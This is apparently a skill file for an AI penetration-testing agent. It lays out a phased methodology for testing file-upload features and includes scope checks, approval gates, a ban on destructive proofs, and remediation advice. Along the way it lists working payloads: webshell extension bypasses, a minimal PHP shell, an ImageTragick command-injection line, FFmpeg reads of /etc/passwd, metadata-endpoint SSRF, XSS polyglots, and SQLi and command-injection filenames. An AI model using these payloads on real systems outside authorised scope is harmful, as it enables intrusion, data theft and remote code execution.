---
id: file-upload
name: File Upload
description: "Validation bypass, storage-path abuse, parser differentials, processing-chain exploitation and upload-to-RCE chains across PHP, ASP, JSP, IIS, Nginx, Apache, ImageMagick, FFmpeg and cloud storage."
aliases: [upload, file-upload, unrestricted-upload]
triggers: [upload, file upload, multipart, content type, extension, polyglot, parser differential, zip slip, imagetragick, presigned url]
route: upload
---

# File Upload

<!-- Authority: AGENTS.md > prioritization.md > this skill. Do not weaken scope, evidence or FP gates. -->
<!-- Tool watchdog applies: any bulk uploader / fuzzer > 5 minutes triggers the check below. -->
<!-- No destructive proofs: no webshell execution on production, no zip bomb, no pixel flood, no decompression bomb. -->
<!-- ImageMagick / FFmpeg / Ghostscript CVEs: hypothesis only until explicit approval + non-prod target. -->
<!-- OOB uses only the user-provided Collaborator/Interactsh domain. Never self-trigger. -->

## When to use

Any feature that accepts files: profile image, avatar, document import, attachment,
bulk importer, archive upload, SVG/XML/OOXML import, media converter, PDF preview,
CSV import, or "upload from URL".

Also use when:

- An endpoint returns a stored file URL, a signed URL, a preview URL, or a proxy URL.
- A rich-text editor (FCKeditor, CKEditor, eWebEditor, KindEditor, UEditor) is present.
- A cloud bucket is writable via presigned URL, SAS token, or signed URL.
- The filename, metadata, or preview reflects into HTML, admin panels, PDFs, CSVs, or logs.

## Preconditions

- Scope confirmed by `runtime_preflight.py` with explicit `--scope` patterns.
- One account you own; two if cross-tenant read/overwrite is needed.
- A benign marker file (`marker.txt` or `marker.png`) for first-pass mapping.
- OOB: user-provided Collaborator/Interactsh domain recorded in
  `notes/session-bootstrap.md`. Never curl/browse it yourself.
- Stop condition written: first proof of execution, cross-tenant read, or
  path traversal write, then stop.
- Tool watchdog armed (see below).

## Tool watchdog (mandatory rule)

Any command running **more than 5 minutes** triggers:

1. Is it producing output? Inspect log, stdout, `ps -o pid,etime,pcpu,pmem,cmd -p <pid>`, `lsof -p <pid>`.
2. Is it stuck? No new lines in 60s, CPU ~0%, network idle.
3. **Ask the user before killing.** Report: elapsed, last output line, suspected cause, exact kill command.
4. On approval: `SIGTERM`, wait 10s, then `SIGKILL`.
5. Record in `notes/session-bootstrap.md`: tool, start UTC, kill UTC, reason, evidence path.

Applies to bulk uploaders, `ffuf`, `feroxbuster`, `gobuster`, `nuclei`, `exiftool` batch runs, custom fuzz scripts.

## Phase 0 — Map the four trust boundaries

Every upload is tested as four separate boundaries. The bug usually appears in a
different stage than the one where the file was uploaded.

1. **Accept**: what validation runs before storage? (extension, MIME, magic bytes, size, name)
2. **Store**: where and under what name/permissions? (path, rename, CDN, bucket, ACL)
3. **Process**: what background tools touch it? (resize, transcode, extract, scan, PDF render)
4. **Serve**: how is it later served? (inline, attachment, signed, proxied, CDN, transform)

## Phase 1 — Recon questions (answer before payloads)

- [ ] Which extensions are allowed, denied, or normalized?
- [ ] Does the backend trust extension, MIME, magic bytes, or all three?
- [ ] Is the file renamed, transcoded, unzipped, scanned, or re-hosted?
- [ ] Is retrieval direct, proxied, signed, or served from a CDN?
- [ ] Can one user predict or overwrite another user's file path?
- [ ] Do filenames, metadata, or previews reflect into HTML, logs, admin, PDFs?
- [ ] Is the same bucket used for upload and serve? (write → stored XSS)
- [ ] Are presigned URL headers/paths fully signed?

## Phase 2 — Validation bypass (one variable at a time)

### Extension bypass

- [ ] Double extension: `shell.php.jpg`, `shell.php.png`, `shell.php.txt`
- [ ] Reverse double: `shell.jpg.php`
- [ ] Case toggles: `.pHp`, `.pHP5`, `.PhAr`, `.aSp`, `.jSp`, `.ASPX`
- [ ] Trailing dot / space: `shell.php.`, `shell.php%20`, `shell.php\x20`
- [ ] Null byte (legacy): `shell.php%00.jpg`, `shell.php\x00.jpg`
- [ ] Unknown trailing extension: `shell.php.xxxxx`
- [ ] NTFS ADS (IIS): `shell.asp::$DATA`
- [ ] Semicolon (IIS): `shell.asp;.jpg`
- [ ] Newline (Apache CVE-2017-15715): `shell.php\x0a`
- [ ] Alternate PHP: `.phtm`, `.phtml`, `.phps`, `.pht`, `.php2`, `.php3`, `.php4`, `.php5`, `.shtml`, `.phar`, `.pgif`, `.inc`
- [ ] Alternate ASP: `.asa`, `.cer`, `.cdx`, `.ashx`, `.asmx`
- [ ] Alternate JSP: `.jspx`, `.jsw`, `.jsv`, `.jspf`
- [ ] Alternate ColdFusion: `.cfm`, `.cfml`, `.cfc`, `.dbm`

### Content-Type bypass

- [ ] `application/x-php` → `image/jpeg` / `image/png` / `image/gif`
- [ ] `application/octet-stream` → `image/*`
- [ ] Multipart `Content-Type` mismatch vs file body
- [ ] Browser vs proxy rewrite of the boundary
- [ ] `Content-Disposition` filename vs body filename mismatch

### Content-based bypass

- [ ] `GIF89a;` prefix + PHP payload + `Content-Type: image/gif`
- [ ] Minimal shell: `(<?=`$_GET[x]`?>)` (small, bypasses length checks)
- [ ] Polyglot: GIF/PNG/JPEG header + dangerous tail (see Phase 5)
- [ ] SVG with `<script>` / `onload` / `<foreignObject>` (see Phase 5)

### Whitelist bypass (filename variants)

```text
file.jpg.php
file.php.jpg
file.php.blah123jpg
file.php%00.jpg
file.php\x00.jpg
file.php%00
file.php%20
file.php%0d%0a.jpg
file.php.....
file.php/file.php.
file.php#.png
file..html
```

## Phase 3 — Storage and retrieval abuse

### Predictable paths

Look for: `/uploads/<user_id>/avatar.png`, `/files/<org_slug>/report.pdf`,
`/cdn/tmp/<uuid>/<filename>`.

- [ ] Cross-tenant read by guessing IDs, slugs, or UUIDs (bounded, log every guess)
- [ ] Overwrite by reusing another user's filename (proof-only on your own second account first)
- [ ] Path normalization bug in filename or archive member
- [ ] Private file exposed via direct object URL despite UI-level access control
- [ ] Moderation/quarantine path still publicly reachable

### Filename reflection

A safe file is dangerous if the filename reflects into:

- [ ] Gallery HTML → stored XSS
- [ ] Admin moderation panel → stored XSS in admin context
- [ ] PDF/CSV export job → formula injection, script
- [ ] Logs, audit view, email notifications → header injection, XSS
- [ ] Preview renderer → SSRF, XXE

### Rich text editor path matrix

| Editor | Common upload path | Version indicator |
| --- | --- | --- |
| FCKeditor | `/fckeditor/editor/filemanager/connectors/` | `/fckeditor/_whatsnew.html` |
| CKEditor | `/ckeditor/` | `/ckeditor/CHANGES.md` |
| eWebEditor | `/ewebeditor/` | `/ewebeditor/admin_login.asp` |
| KindEditor | `/kindeditor/attached/` | `/kindeditor/kindeditor.js` |
| UEditor | `/ueditor/net/` or `/ueditor/php/` | `/ueditor/ueditor.config.js` |

## Phase 4 — Processor-chain attacks

The highest-value upload bugs live in asynchronous processors.

| Processor | Risk |
| --- | --- |
| Image resize / thumbnail | parser differential, ImageMagick bugs, metadata reflection |
| Video / audio transcode | FFmpeg parsing, protocol abuse, SSRF |
| Archive extraction | zip slip, overwrite, decompression bomb (do not run) |
| Document import | CSV formula injection, OOXML parsing, macros |
| XML / SVG parsing | XXE, SSRF, local file disclosure |
| HTML → PDF / preview | SSRF, script execution, local file refs |
| AV / DLP scan | unzip depth, nested content, race conditions |

**What to prove**: the file is touched by a processor, the processor behaves
differently from the validator, and that difference creates impact.

## Phase 5 — High-value exploitation paths

### Browser execution

- [ ] SVG served inline → XSS
- [ ] HTML/text upload rendered inline → XSS
- [ ] EXIF/filename reflected into HTML → stored XSS
- [ ] MIME sniffing with missing `X-Content-Type-Options: nosniff`

### XML / document parsing

- [ ] SVG XXE (file read or SSRF)
- [ ] OOXML import → XML entity / parser abuse
- [ ] CSV import → formula execution in analyst workflows

### Server-side execution

- [ ] Image/document converter invoking shell tools (ImageMagick delegates, Ghostscript)
- [ ] Zip slip writing outside intended directory
- [ ] Upload-to-LFI chain: uploaded content later includable
- [ ] Web server parsing differential (IIS/Nginx/Apache)

### Access-control and sharing

- [ ] Private upload via predictable URL
- [ ] Moderation/quarantine path still public
- [ ] One user replacing another's public asset

## Phase 6 — Web server parsing differentials

### IIS

- [ ] Directory parsing: upload to `x.asp/` directory (IIS 6)
- [ ] Semicolon truncation: `shell.asp;.jpg`
- [ ] Encoded space: `shell.asp%20`
- [ ] NTFS ADS: `shell.asp::$DATA`

### Nginx (cgi.fix_pathinfo=1 + PHP-FPM)

- [ ] Access `/uploads/avatar.jpg/.php`
- [ ] Null byte (older versions): `/uploads/avatar.jpg%00.php`
- [ ] Upload legitimate JPG with embedded PHP; access via path-info

### Apache

- [ ] Multi-extension: `shell.php.jpg` with `AddHandler php-script .php`
- [ ] Newline (CVE-2017-15715): `shell.php\x0a`
- [ ] `.htaccess` upload: `AddType application/x-httpd-php .jpg` (only if `.htaccess` uploads are accepted)

### Tomcat

- [ ] PUT blocked → trailing slash: `PUT /shell.jsp/`
- [ ] Windows ADS: `PUT /shell.jsp::$DATA`
- [ ] CVE-2017-12615: readonly=false in `web.xml`

### WebLogic

- [ ] CVE-2018-2894: `/ws_utc/config.do`, `/ws_utc/resources/setting/keystore`
- [ ] Only on non-prod / explicit approval

### Apache Flink

- [ ] CVE-2020-17518: `-F 'jarfile=@shell.jar;filename=../../../../tmp/shell.jar'`
- [ ] Only on non-prod / explicit approval

## Phase 7 — Polyglot files

A file valid in two formats; bypasses format-specific validation.

- [ ] **GIFAR**: GIF header + JAR tail (`cat header.gif payload.jar > gifar.gif`)
- [ ] **PNG + PHP**: PHP in `tEXt` chunk or IDAT; executes when included via LFI
- [ ] **JPEG + JS**: JS in JPEG comment marker (0xFFFE); XSS via MIME sniff
- [ ] **PDF + JS**: `%PDF-1.0` header + JS trailer
- [ ] **SVG + XSS/XXE/SSRF**: `onload`, `<script>`, `<image xlink:href="...">`
- [ ] **GIF + XSS**: `GIF89a/*<svg/onload=alert(1)>*/=alert(document.domain)//;`

## Phase 8 — ImageMagick / Ghostscript / FFmpeg (approval required)

<!-- These are hypothesis-only until explicit user approval + non-prod target. -->
<!-- No live RCE against production. Use a harmless marker (e.g., touch /tmp/poc) if approved. -->

### ImageMagick (CVE-2016-3714 ImageTragick)

- [ ] MVG delegate: `fill 'url(https://.../x.jpg"|id > /tmp/pwned")'`
- [ ] SVG delegate abuse with `xlink:href` pipe
- [ ] Ghostscript sandbox escape via `.eps` / `.ps` / `.pdf` `%pipe%`
- [ ] Check `policy.xml`: MVG, MSL, EPHEMERAL, URL, HTTPS coders disabled?
- [ ] Ghostscript `-dSAFER` enabled?

### FFmpeg

- [ ] HLS playlist `concat:` with `file:///etc/passwd`
- [ ] SSRF via `http://169.254.169.254/...` in HLS
- [ ] AVI + subtitle track referencing URL
- [ ] Concat protocol for local file inclusion

## Phase 9 — Cloud storage upload

### S3 presigned URL

- [ ] Is `content-type` in `SignedHeaders`? If not → change to `text/html` for stored XSS.
- [ ] Is the full key signed or only a prefix? If prefix → `uploads/../admin/config.json`.
- [ ] Is the upload bucket the same as the serve bucket?
- [ ] Is the ACL signed? Can you set `public-read` on sensitive uploads?

### Azure Blob SAS

- [ ] `sr=` (signed resource) container vs service
- [ ] `sp=` (signed permissions) includes write/list?
- [ ] `se=` (expiry) reasonable?

### GCS signed URL

- [ ] `X-Goog-SignedHeaders` includes `content-type`?
- [ ] Resumable upload scope broader than intended?

## Phase 10 — Filename-based injection surfaces

- [ ] Directory traversal in filename: `../../etc/passwd/logo.png`
- [ ] SQLi in filename: `'sleep(10).jpg`, `sleep(10)-- -.jpg`
- [ ] Command injection: `; sleep 10;` (only if a shell tool processes the name)
- [ ] SSRF via "upload from URL" with Collaborator domain
- [ ] Stored XSS via filename reflection
- [ ] Open redirect via SVG `window.location`

## Phase 11 — Authorization and business logic

- [ ] Quota enforced in UI but not API
- [ ] Plan restrictions on upload page but not on import endpoint
- [ ] Ownership checked on list view but not on direct download/replace
- [ ] Approval workflow bypassed by calling the final storage endpoint directly
- [ ] Delete/replace missing object-level authorization
- [ ] Run A/B authorization test when path contains account/project/org IDs

## Phase 12 — Upload success rate model

```text
P(RCE via Upload) = P(bypass_detection) × P(obtain_path) × P(execute_via_webserver)
```

- Without path discovery, a successful bypass is useless.
- Without server parsing, a `.php` upload is just a file.
- All three factors must be proven before reporting RCE.

## High-value signals

- Server-side execution of uploaded content (proof: harmless marker executed).
- File served from the application origin with an executable MIME type and no `nosniff`.
- Path traversal writes outside the intended directory (proof: marker file, not a shell).
- Uploaded file readable by another tenant (proof: your second account reads your first's file).
- Uploaded file overwrites another user's asset (proof: your own two accounts).
- Processor touches the file and behaves differently from the validator.
- Presigned URL allows content-type or path change.

## Evidence

- Original upload request (raw) + stored file URL + retrieval response headers.
- Exact bypass variant (extension, content-type, magic byte, path, header).
- Proof of execution / cross-tenant read / traversal write with a harmless marker.
- Processor evidence (job id, log excerpt, output file).
- One-sentence impact statement and stop point.
- Redact cookies, tokens, PII; keep raw locally.

## False positives

- Files stored on an isolated CDN with `Content-Disposition: attachment`.
- Extension accepted but content re-encoded or sanitized.
- Upload requires an admin account that already has code execution.
- SVG served with `Content-Type: image/svg+xml` but `Content-Security-Policy: sandbox` blocks script.
- Path traversal accepted but stored under a UUID, not the requested path.
- MIME sniffing blocked by `X-Content-Type-Options: nosniff`.
- Processor exists but is disabled or sandboxed (verify before claiming RCE).
- Presigned URL signed the content-type (so the bypass fails).

## Learning engine hooks (optional, recommended)

- `during_testing` signals: `extension_bypass`, `content_type_bypass`,
  `magic_byte_bypass`, `parser_differential`, `zip_slip`, `ssrf_via_upload`,
  `xss_via_upload`, `cross_tenant_upload`, `overwrite_victim`, `presigned_misconfig`.
- `after_finding` severity calibrated by `prioritization.md`; non-confirmed capped at P2.

## Promotion & FP gate

- Never promote past `OBSERVATION` without reproducing twice from a clean session.
- Apply the ten-question FP gate in `prioritization.md` (Ten-question FP gate) before any report.
- Stop at the first proof of execution / cross-tenant read / traversal write.
- No destructive proofs: no webshell execution on production, no zip bomb,
  no pixel flood, no decompression bomb.
- ImageMagick / FFmpeg / Ghostscript CVEs require explicit approval + non-prod.
- Cloud presigned URL tests on your own bucket or explicit scope only.

## Reporting

Describe the four boundaries (accept/store/process/serve), the bypass used, the
storage path, the execution context, and the impact class. Include the raw
upload request, the retrieval response, and the harmless marker proof.
Recommend: server-side content sniffing, re-encoding, isolated storage with
`Content-Disposition: attachment`, `X-Content-Type-Options: nosniff`, restrictive
CSP, and signed content-type in cloud URLs.
